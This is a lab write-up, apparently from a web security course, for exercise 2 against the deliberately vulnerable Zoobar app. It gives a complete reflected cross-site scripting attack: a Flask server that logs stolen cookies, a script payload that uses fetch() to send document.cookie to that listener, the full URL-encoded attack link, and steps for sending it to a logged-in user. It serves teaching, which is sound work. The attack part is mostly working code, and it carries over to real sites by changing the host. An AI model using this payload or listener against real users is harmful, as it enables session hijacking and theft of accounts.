# XSS Implementation - Exercise 2: Remote Exfiltration

## Objective
The goal is to steal a Zoobar user's session cookie and send it to an attacker-controlled server. This builds upon the previous exercise by exfiltrating the data instead of just displaying it locally.

## Method
We will use a similar Reflected XSS vulnerability in `zoobar/users.py`. However, the JavaScript payload will be modified to send `document.cookie` to a listening server.

### 1. The Listening Server
A simple Flask server (`exfiltration_server.py`) is used to listen for the stolen cookie. When a request is received at the `/log` endpoint, it prints the `cookie` query parameter.

```python
from flask import Flask, request

app = Flask(__name__)

@app.route('/log')
def log():
    cookie = request.args.get('cookie')
    print(f"[*] Stolen cookie: {cookie}")
    return "OK"

if __name__ == '__main__':
    app.run(port=8001)
```

### 2. The Payload
The new payload uses the `fetch()` API to send the cookie to our server without redirecting the user or requiring any interaction.

**Payload:** `"><script>fetch('http://localhost:8001/log?cookie=' + encodeURIComponent(document.cookie));</script>`

### 3. The Attack URL
The final URL-encoded version of the attack is:
`http://localhost:8080/zoobar/index.cgi/users?user=%22%3E%3Cscript%3Efetch('http%3A//localhost%3A8001/log%3Fcookie%3D'%20%2B%20encodeURIComponent(document.cookie))%3B%3C/script%3E`

## Execution Steps

1.  **Start the listener:**
    ```bash
    python3 -m flask --app exfiltration_server.py run --port=8001
    ```

2.  **Send the malicious URL to a logged-in Zoobar user.**

3.  **Monitor the listener's console output to see the captured cookie.**
